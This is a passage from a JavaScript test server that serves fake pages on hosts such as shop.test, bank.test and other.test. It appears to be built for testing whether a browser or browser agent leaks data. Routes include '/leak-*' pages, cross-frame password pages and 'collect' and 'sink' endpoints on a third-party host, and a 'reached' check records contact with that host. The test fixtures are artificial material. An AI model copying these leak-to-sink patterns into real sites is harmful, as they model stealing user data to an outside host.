    }
    const vector = host === "shop.test" && /^\/vector-view\/(\d+)$/.exec(path);
    if (vector && VIEW_ACTS[Number(vector[1])]) {
      res.writeHead(200, { "content-type": "text/html; charset=utf-8", "cache-control": "no-store" }).end(page("A view act", onTest(VIEW_ACTS[Number(vector[1])].html, this.port)));
      return;
    }
    const pages = {
      "news.test": { "/article": ARTICLE, "/long": LONG, "/inner": INNER(CROSS_FRAME_PASSWORD), "/hub": HUB(this.port) },
      "shop.test": {
        "/to-bank": TO_BANK(this.port),
        "/huge": HUGE,
        "/search-form": SEARCH_FORMS(this.port),
        "/results": RESULTS,
        "/save": req.method === "POST" ? SAVED : RESULTS,
        "/no-fit": NO_FIT,
        // GET: the form; POST (its Submit): an answer no cut makes fit.
        "/submit-grows": req.method === "POST" ? NO_FIT : SUBMIT_FORM,
        "/grows": GROWS(NO_FIT.slice(NO_FIT.indexOf("<form"), NO_FIT.lastIndexOf("</form>") + 7)),
        "/controls": CONTROLS,
        "/signs": SIGNS,
        "/mover": MOVER,
        "/controls2": CONTROLS2,
        "/popup-at-load": POPUP_AT_LOAD,
        "/frame-top": FRAME_TOP,
        "/frame-top-inner": FRAME_TOP_INNER,
        "/article-moved": page("Moved here", "<h1>Moved here</h1>"),
        ...Object.fromEntries(Object.entries(AT_LOAD).map(([name, body]) => ["/at-load-" + name, body])),
        ...Object.fromEntries(Object.entries(ORDERS).map(([name, body]) => ["/order-" + name, body])),
        "/menus": MENUS(this.port),
        "/view": VIEW(this.port, Number(new URL(req.url, "https://x").searchParams.get("page") || 1)),
        "/track": OTHER,
        "/hand-checkout": HAND_CHECKOUT, "/thank-you": HAND_THANKS,
        "/contact": CONTACT, "/contact-thanks": CONTACT_THANKS,
        "/form": FORM, "/look-frame-pw": LOOK_FRAME_PW, "/look-frame-card": LOOK_FRAME_CARD, "/look-frame-pad": LOOK_FRAME_PAD, "/look-many": LOOK_MANY, "/look-few": LOOK_MANY.replace(/<span>item (\d{3,4})<\/span>/g, ""), "/confirm": CONFIRM, "/account": ACCOUNT, "/links": LINKS(this.port), "/frames": FRAMES(this.port), "/inner": INNER(FRAME_PASSWORD),
        ...Object.fromEntries(Object.entries(LEAVE).map(([name, make]) => ["/leave-" + name, make(this.port)])),
        ...Object.fromEntries(LEAK_VIAS.map((via) => ["/leak-" + via, LEAK(this.port, via)])),
        "/leak-held-img": LEAK(this.port, "img", "form"),
        "/leak-personal-img": LEAK(this.port, "img", "personal"),
      },
      "bank.test": { "/": BANK },
      "other.test": { "/": OTHER, "/collect": OTHER, "/account": ACCOUNT, "/sink": SINK },
    };
    const body = (pages[host] || {})[path];
    if (!body) {
      res.writeHead(404, { "content-type": "text/plain" }).end("not found");
      return;
    }
    // `?bfcache=1`: a page Chrome may keep in its back/forward cache (no `no-store`), so a Back to it commits with no request.
    const cacheable = new URL(req.url, "https://x").searchParams.get("bfcache") === "1";
    res.writeHead(200, { "content-type": "text/html; charset=utf-8", ...(cacheable ? {} : { "cache-control": "no-store" }) }).end(body);
  }

  /** Whether `host` was asked for anything since the start. */
  reached(host) {
    return this.hits.some((h) => h.startsWith(host + " "));
  }

  async stop() {
    this.server.closeAllConnections();
    await new Promise((resolve) => this.server.close(resolve));
    rmSync(this.dir, { recursive: true, force: true });
  }
}
